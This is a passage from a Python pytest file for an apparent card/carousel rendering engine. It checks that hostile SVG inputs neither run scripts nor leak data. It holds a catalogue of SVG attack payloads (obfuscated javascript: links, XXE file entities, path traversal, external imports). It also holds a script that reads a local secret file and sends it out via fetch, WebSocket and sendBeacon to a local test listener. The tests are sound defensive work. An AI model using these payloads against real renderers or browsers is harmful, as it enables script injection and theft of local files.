    "a_href_js": '<svg {NS}><a href="javascript:{JS}"><rect width="400" height="400"/></a></svg>',
    "a_href_tab_js": '<svg {NS}><a href="java&#9;script:{JS}"><rect width="400" height="400"/></a></svg>',
    "a_href_nl_js": '<svg {NS}><a href="&#10;javascript:{JS}"><rect width="400" height="400"/></a></svg>',
    "a_href_ctrl_js": '<svg {NS}><a href="&#x7f;javascript:{JS}"><rect width="400" height="400"/></a></svg>',
    "entity_js": '<svg {NS}><a href="&#106;avascript:{JS}"><rect width="400" height="400"/></a></svg>',
    "use_external": '<svg {NS}><use href="{HTTP}/use.svg#x"/><use href="{TXT}#x"/><use href="data:image/svg+xml,'
                    '%3Csvg%20xmlns=%22http://www.w3.org/2000/svg%22%20id=%22x%22%3E%3Cimage%20href=%22y%22%20'
                    'onerror=%22document.title=1%22/%3E%3C/svg%3E#x"/></svg>',
    "style_import": '<svg {NS}><style>@import url("{HTTP}/imp.css"); rect{{fill:url("{HTTP}/fill.svg#g")}} '
                    'svg{{background:url("{HTTP}/bg.png")}}</style><rect width="5" height="5"/></svg>',
    "style_attr_url": '<svg {NS}><rect width="400" height="400" style="fill:url({HTTP}/f.svg#g)"/></svg>',
    "fill_url_http": '<svg {NS}><rect width="400" height="400" fill="url({HTTP}/f.svg#g)"/></svg>',
    "nested_svg": '<svg {NS}><svg><svg onload="{JS}"><g><image href="x" onerror="{JS}"/></g></svg></svg></svg>',
    "image_http": '<svg {NS}><image href="{HTTP}/img.png" width="5" height="5"/><feImage/></svg>',
    "iframe_xhtml": '<svg {NS}><foreignObject width="100" height="100"><iframe xmlns="http://www.w3.org/1999/xhtml" '
                    'src="{TXT}"/></foreignObject><h:iframe xmlns:h="http://www.w3.org/1999/xhtml" src="{TXT}" '
                    'onload="{JS}"/></svg>',
    "html_noxmlns_trick": '<svg><image href="x" onerror="{JS}"/></svg>',
    "cdata_script": '<svg {NS}><script><![CDATA[{JS}]]></script></svg>',
    "doctype_entity": '<!DOCTYPE svg [<!ENTITY e "on">]><svg {NS}><image href="x" &e;error="{JS}"/></svg>',
    "xxe_file": '<!DOCTYPE svg [<!ENTITY e SYSTEM "{TXT}">]><svg {NS}><text y="20">&e;</text></svg>',
    "filter_feimage_file": '<svg {NS} width="400" height="400"><filter id="f"><feImage href="{SEG}" width="400" '
                           'height="400"/></filter><rect width="400" height="400" filter="url(#f)"/></svg>',
    "image_file_abs": '<svg {NS} viewBox="0 0 400 400"><image href="{SEG}" width="400" height="400" '
                      'preserveAspectRatio="none"/></svg>',
    "image_dotdot": '<svg {NS} viewBox="0 0 400 400"><image href="../segredo/segredo.png" width="400" height="400" '
                    'preserveAspectRatio="none"/></svg>',
    "iframe_in_svgns_src": '<svg {NS}><iframe src="{TXT}"/></svg>',
    "set_href_on_image_file": '<svg {NS} viewBox="0 0 400 400"><image width="400" height="400" '
                              'preserveAspectRatio="none"><set attributeName="href" to="{SEG}"/></image></svg>',
    "set_href_js_xlink": '<svg {NS}><a><rect width="400" height="400"/><set attributeName="xlink:href" '
                         'to="javascript:{JS}"/></a></svg>',
    "set_dataurl": '<svg {NS}><a><rect width="400" height="400"/><set attributeName="href" '
                   'to="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;"/></a></svg>',
}
_IMAGEM_DE_FORA = ("filter_feimage_file", "image_file_abs", "image_dotdot", "set_href_on_image_file")


@pytest.mark.navegador
@pytest.mark.parametrize("nome", sorted(ATAQUES))
def test_svg_de_ataque_nao_roda_nem_vaza(tmp_path, escuta, nome):
    from motor import render
    os.makedirs(str(tmp_path / "segredo"))
    seg = str(tmp_path / "segredo" / "segredo.png")
    Image.new("RGB", (50, 50), (255, 0, 0)).save(seg)
    txt = str(tmp_path / "segredo" / "segredo.txt")
    with open(txt, "w") as f:
        f.write("SEGREDO")
    http = "http://127.0.0.1:%d" % escuta["porta"]
    js = ("document.title='PWN';window.cmPwn=1;"
          "try{var x=new XMLHttpRequest();x.open('GET','%s',false);x.send();fetch('%s/xhr?'+x.responseText)}catch(e){};"
          "fetch('%s/f').catch(function(){});"
          "try{new WebSocket('ws://127.0.0.1:%d/ws')}catch(e){};"
          "try{navigator.sendBeacon('%s/b','x')}catch(e){}") % (Path(txt).as_uri(), http, http, escuta["porta"], http)
    svg = ATAQUES[nome].replace("{{", "\0").replace("}}", "\1").format(
        NS=_NS, JS=js, SEG=Path(seg).as_uri(), TXT=Path(txt).as_uri(), HTTP=http).replace("\0", "{").replace("\1", "}")
    # o projeto fica numa pasta irmã de segredo/, pra que "../segredo/..." aponte pra fora dele
    pasta = _sessao_com_svg(tmp_path, svg)
    with render.Sessao(pasta) as s:
        pg = s._pagina()
        pg.wait_for_timeout(300)
        pg.mouse.click(300, 300)
        pg.evaluate("""() => document.querySelectorAll('.peca[data-id="p1"], .peca[data-id="p1"] *')
                       .forEach(e => e.dispatchEvent(new MouseEvent('click', {bubbles: true, cancelable: true})))""")
        pg.wait_for_timeout(400)
        assert pg.title() == "carrossel maravi"
        assert pg.evaluate("() => window.cmPwn") is None
        assert pg.url.endswith("render.html") and len(pg.context.pages) == 1
        (saida,) = s.png(str(tmp_path / "saida"))
        assert s.rede["liberados"] >= 1
    assert escuta["recebido"] == []
    if nome in _IMAGEM_DE_FORA:
        with Image.open(saida) as im:
            assert not _perto(im.convert("RGB").getpixel((300, 300)), (255, 0, 0), tol=60)


@pytest.mark.navegador
def test_desenho_com_imagem_relativa_do_projeto(tmp_path):
    from motor import render
    svg = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 400">'
           '<image href="marca/elementos/x.png" width="400" height="400" preserveAspectRatio="none"/></svg>')
    pasta = _sessao_com_svg(tmp_path, svg)
    _imagem(os.path.join(pasta, "marca", "elementos", "x.png"), (20, 20), (0, 0, 255))
    ((px,),) = _pixels(render.png(pasta), (300, 300))
    assert _perto(px, (0, 0, 255))


def _degrade_g(cor):
    return ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><defs><linearGradient id="g">'
            '<stop offset="0" stop-color="%s"/><stop offset="1" stop-color="%s"/></linearGradient></defs>'
            '<rect width="10" height="10" fill="url(#g)"/></svg>' % (cor, cor))


@pytest.mark.navegador
def test_dois_desenhos_com_o_mesmo_id(tmp_path):
    from motor import render
    p1 = {"id": "p1", "tipo": "desenho", "x": 100, "y": 100, "l": 300, "a": 300, "svg": _degrade_g("#ff0000")}
    p2 = {"id": "p2", "tipo": "desenho", "x": 600, "y": 600, "l": 300, "a": 300, "svg": _degrade_g("#0000ff")}
    pasta = _prj(tmp_path, [_card([p1, p2], fundo={"tipo": "cor", "cor": "#ffffff"})])
    ((a, b),) = _pixels(render.png(pasta), (250, 250), (750, 750))
    assert _perto(a, (255, 0, 0)) and _perto(b, (0, 0, 255)), (a, b)


@pytest.mark.navegador
def test_svg_nao_toma_a_mascara_do_recorte(tmp_path):
    from motor import render
    tomar = ('<svg xmlns="http://www.w3.org/2000/svg"><mask id="cm-recorte-1">'
             '<rect width="9999" height="9999" fill="white"/></mask><filter id="cm-tons-1"/></svg>')
    desenho = {"id": "p1", "tipo": "desenho", "x": 0, "y": 0, "l": 10, "a": 10, "svg": tomar}
    pasta = _com_recorte(tmp_path, {"escurecer": 0.5}, pecas_meio=[_PRETO])
    d = projeto.ler(pasta)
    d["cards"].insert(0, _card([desenho], "c0"))  # o svg vem antes no documento
    projeto.gravar(pasta, d)
    _, saida = render.png(pasta)
    ((pessoa, preto),) = _pixels([saida], (540, 675), (540, 200))
    assert _perto(preto, (0, 0, 0), tol=3), preto  # fora da pessoa a máscara do recorte esconde a foto
    assert pessoa[0] > 60  # e a pessoa aparece


@pytest.mark.navegador
def test_csp_e_websocket_bloqueados(tmp_path, escuta):
    from motor import render
    pasta = _sessao_com_svg(tmp_path, "<svg/>")
    with render.Sessao(pasta) as s:
        pg = s._pagina()
        # mesmo um script colocado na página não roda, e a página não abre conexões
        pg.evaluate("""(porta) => {
            const sc = document.createElement('script'); sc.textContent = 'window.cmPwn = 1'; document.body.appendChild(sc);
            const a = document.createElement('a'); a.href = 'javascript:window.cmPwn = 2'; document.body.appendChild(a); a.click();
            try { new WebSocket('ws://127.0.0.1:' + porta + '/csp'); } catch (e) {}
            fetch('http://127.0.0.1:' + porta + '/csp').catch(() => {});
        }""", escuta["porta"])
        pg.wait_for_timeout(300)
        assert pg.evaluate("() => window.cmPwn") is None
        assert s.rede["websockets"] == 1  # pego pela rota de WebSocket, nunca ligado ao servidor
        # segunda camada: numa página sem a política, o WebSocket é interceptado e não chega a lugar nenhum
        sem_csp = Path(pasta) / "sem-csp.html"  # dentro do projeto: a rota só libera arquivo de lá
        sem_csp.write_text("<!doctype html><title>x</title>")
        outra = pg.context.new_page()
        outra.goto(sem_csp.as_uri())
        outra.evaluate("(porta) => { new WebSocket('ws://127.0.0.1:' + porta + '/rota'); }", escuta["porta"])
        outra.wait_for_timeout(300)
        assert s.rede["websockets"] == 2
    assert escuta["recebido"] == []


# ---------------------------------------------------------------- tarja com âncora

def _tarja_anc(id, x, y, **kw):
    texto = {"trechos": [{"t": "abc def", "voz": "conversa"}], "tam": 40, "papel": "detalhe"}
    p = {"id": id, "tipo": "tarja", "x": x, "y": y, "cor": "#ff0000", "pad": {"x": 30, "y": 10}, "texto": texto}
    p.update(kw)
    return p


@pytest.mark.navegador
def test_tarja_ancora_dir_encosta_em_x(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_tarja_anc("p1", 972, 100, ancora="dir"), _tarja_anc("p2", 108, 400),
                                   _tarja_anc("p3", 972, 700, ancora="dir", l=300)],
                                  fundo={"tipo": "cor", "cor": "#ffffff"})])
    med = render.medir(pasta)
    m1, m2, m3 = (_medida(med, p) for p in ("p1", "p2", "p3"))
    assert m1["x"] + m1["l"] == pytest.approx(972, abs=1)
    assert m1["y"] == pytest.approx(100, abs=0.5)
    assert m1["l"] == pytest.approx(m2["l"], abs=0.5)
    assert m3["x"] == pytest.approx(672, abs=1) and m3["l"] == pytest.approx(300, abs=0.5)
    # o que se desenha bate com a medida
    (arq,) = render.png(pasta)
    im = Image.open(arq).convert("RGB")
    assert _perto(im.getpixel((969, 110)), (255, 0, 0))
    assert _perto(im.getpixel((976, 110)), (255, 255, 255))
    assert _perto(im.getpixel((int(m1["x"]) + 3, 110)), (255, 0, 0))
    assert _perto(im.getpixel((int(m1["x"]) - 4, 110)), (255, 255, 255))


@pytest.mark.navegador
def test_tarja_ancora_centro(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_tarja_anc("p1", 540, 100, ancora="centro"),
                                   _tarja_anc("p2", 540, 400, ancora="centro", rot=90)])])
    med = render.medir(pasta)
    m1, m2 = _medida(med, "p1"), _medida(med, "p2")
    assert m1["x"] + m1["l"] / 2 == pytest.approx(540, abs=1)
    # girada em volta do próprio centro: o centro continua em x
    assert m2["x"] + m2["l"] / 2 == pytest.approx(540, abs=1)
    assert m2["l"] == pytest.approx(m1["a"], abs=1)


@pytest.mark.navegador
def test_tarja_sem_ancora_igual_a_antes(tmp_path):
    from motor import render
    cards = [_card([_tarja_anc("p1", 300, 100), _tarja_anc("p2", 300, 400, rot=8, l=280)],
                   fundo={"tipo": "cor", "cor": "#ffffff"})]
    sem = _prj(tmp_path, cards, nome="sem")
    com = _prj(tmp_path, [_card([_tarja_anc("p1", 300, 100, ancora="esq"),
                                 _tarja_anc("p2", 300, 400, rot=8, l=280, ancora="esq")],
                                fundo={"tipo": "cor", "cor": "#ffffff"})], nome="com")
    assert render.medir(sem) == render.medir(com)
    (a,) = render.png(sem)
    (b,) = render.png(com)
    assert Image.open(a).tobytes() == Image.open(b).tobytes()
    m = _medida(render.medir(sem), "p1")
    assert (m["x"], m["y"]) == (pytest.approx(300), pytest.approx(100))
